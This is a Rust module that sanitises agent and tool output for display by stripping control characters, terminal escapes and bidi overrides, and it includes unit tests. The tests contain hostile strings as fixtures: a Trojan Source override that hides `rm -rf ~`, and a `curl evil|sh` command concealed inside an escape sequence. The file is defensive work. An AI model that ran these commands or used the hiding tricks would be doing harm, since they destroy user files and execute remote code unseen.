//! Text from agents made safe to show: what notification bodies get, and
//! bidi controls and terminal escapes too.
//!
//! Everything in the message stream is text an agent (or a tool it ran)
//! wrote, so it is plain text, never markup, and it is cleaned here: control
//! characters go (except newline and tab), as in notification bodies;
//! terminal escape sequences go whole, so a command's coloured output does
//! not leave `[31m` behind; and bidirectional formatting characters go, so
//! text cannot show in an order other than the one it runs in (a command
//! that reads `ls # safe` but is something else).

use serde_json::Value;

/// Bidirectional formatting characters: embeddings, overrides, isolates and
/// marks.
fn is_bidi(c: char) -> bool {
    matches!(
        c,
        '\u{061C}' | '\u{200E}' | '\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}'
    )
}

/// `text` without control characters (but `\n` and `\t`), terminal escape
/// sequences or bidi controls.
pub fn clean(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\u{1b}' {
            match chars.peek() {
                // CSI: parameters and intermediates, then one final byte.
                // Anything else ends it and is kept, so a stray `ESC [`
                // cannot hide the text after it.
                Some('[') => {
                    chars.next();
                    while let Some(&c) = chars.peek() {
                        if ('\u{20}'..='\u{3f}').contains(&c) {
                            chars.next();
                            continue;
                        }
                        if ('\u{40}'..='\u{7e}').contains(&c) {
                            chars.next();
                        }
                        break;
                    }
                }
                // OSC (titles, links): up to BEL or ST.
                Some(']') => {
                    chars.next();
                    while let Some(c) = chars.next() {
                        if c == '\u{7}' {
                            break;
                        }
                        if c == '\u{1b}' && chars.peek() == Some(&'\\') {
                            chars.next();
                            break;
                        }
                    }
                }
                // Two-character escapes.
                Some(_) => {
                    chars.next();
                }
                None => {}
            }
            continue;
        }
        if (c.is_control() && c != '\n' && c != '\t') || is_bidi(c) {
            continue;
        }
        out.push(c);
    }
    out
}

/// `text` without control characters (but `\n` and `\t`) or bidi controls,
/// one character at a time: escape sequences are not removed whole, so
/// nothing printable is ever dropped. For what a tool runs with (inputs,
/// commands), where hidden text would be allowed unseen.
pub fn clean_input(text: &str) -> String {
    text.chars()
        .filter(|&c| !((c.is_control() && c != '\n' && c != '\t') || is_bidi(c)))
        .collect()
}

/// `text` cleaned and cut to `max` characters (with `…`), and whether it
/// was cut.
pub fn cut_text(text: &str, max: usize) -> (String, bool) {
    cut(clean(text), max)
}

/// [`cut_text`] with [`clean_input`].
pub fn cut_input(text: &str, max: usize) -> (String, bool) {
    cut(clean_input(text), max)
}

fn cut(text: String, max: usize) -> (String, bool) {
    match text.char_indices().nth(max) {
        Some((i, _)) => (format!("{}…", &text[..i]), true),
        None => (text, false),
    }
}

/// `text` cut to at most `max` bytes, on a character boundary.
pub fn cut_bytes(text: &str, max: usize) -> (String, bool) {
    if text.len() <= max {
        return (text.to_owned(), false);
    }
    let mut end = max;
    while !text.is_char_boundary(end) {
        end -= 1;
    }
    (format!("{}…", &text[..end]), true)
}

/// `value` (a tool's input) with every string (keys too) cleaned as input
/// ([`clean_input`]) and cut to `max` characters; `cut` is set if any was.
pub fn clean_value(value: &Value, max: usize, cut: &mut bool) -> Value {
    match value {
        Value::String(s) => {
            let (s, c) = cut_input(s, max);
            *cut |= c;
            Value::String(s)
        }
        Value::Array(items) => {
            Value::Array(items.iter().map(|v| clean_value(v, max, cut)).collect())
        }
        Value::Object(map) => Value::Object(
            map.iter()
                .map(|(k, v)| (cut_input(k, 256).0, clean_value(v, max, cut)))
                .collect(),
        ),
        other => other.clone(),
    }
}

/// `value` cleaned, its strings cut to 4096 characters, then shorter until
/// it is at most `max_bytes` as JSON; past that, `{}`. Whether anything was
/// cut.
pub fn bounded_value(value: &Value, max_bytes: usize) -> (Value, bool) {
    for limit in [4096, 1024, 256, 64] {
        let mut cut = false;
        let out = clean_value(value, limit, &mut cut);
        if out.to_string().len() <= max_bytes {
            return (out, cut);
        }
    }
    (Value::Object(Default::default()), true)
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn controls_escapes_and_bidi_go() {
        assert_eq!(clean("a\tb\nc\rd\u{0}e\u{7f}f"), "a\tb\ncdef");
        assert_eq!(clean("\u{1b}[1;31mred\u{1b}[0m ok"), "red ok");
        assert_eq!(
            clean("\u{1b}]0;title\u{7}x\u{1b}]8;;http://a\u{1b}\\y"),
            "xy"
        );
        assert_eq!(clean("\u{1b}=z\u{1b}"), "z");
        // Trojan Source: an override that would show `ls # } safe`.
        assert_eq!(
            clean("ls \u{202E}efas #\u{2066} rm -rf ~\u{2069}\u{200F}"),
            "ls efas # rm -rf ~"
        );
        assert_eq!(clean("\u{9b}31m"), "31m");
        assert_eq!(clean("naïve — 日本"), "naïve — 日本");
        // A stray CSI ends at what cannot be in one.
        assert_eq!(clean("a\u{1b}[ 日本 b"), "a日本 b");
    }

    #[test]
    fn inputs_never_hide_text() {
        // The tool runs `ls`, then `curl evil|sh`; whole-sequence stripping
        // would show only `ls `.
        let command = "ls \u{1b}]; curl evil|sh;\u{7}";
        assert_eq!(clean(command), "ls ");
        assert_eq!(clean_input(command), "ls ]; curl evil|sh;");
        let mut cut = false;
        assert_eq!(
            clean_value(&json!({"command": command}), usize::MAX, &mut cut),
            json!({"command": "ls ]; curl evil|sh;"})
        );
        assert!(!cut);
    }

    #[test]
    fn cutting() {
        assert_eq!(cut_text("héllo", 3), ("hél…".into(), true));
        assert_eq!(cut_text("héllo", 5), ("héllo".into(), false));
        assert_eq!(cut_bytes("héllo", 2), ("h…".into(), true));
        let (v, cut) = bounded_value(
            &json!({"a": "x".repeat(5000), "b": [1, "\u{202E}y"]}),
            1 << 20,
        );
        assert!(cut);
        assert_eq!(v["a"].as_str().unwrap().chars().count(), 4097);
        assert_eq!(v["b"], json!([1, "y"]));
        let (v, cut) = bounded_value(&json!({"a": "x".repeat(5000)}), 300);
        assert!(cut);
        assert_eq!(v["a"].as_str().unwrap().chars().count(), 257);
        assert_eq!(
            bounded_value(&json!({"k": "v"}), 100),
            (json!({"k": "v"}), false)
        );
    }
}
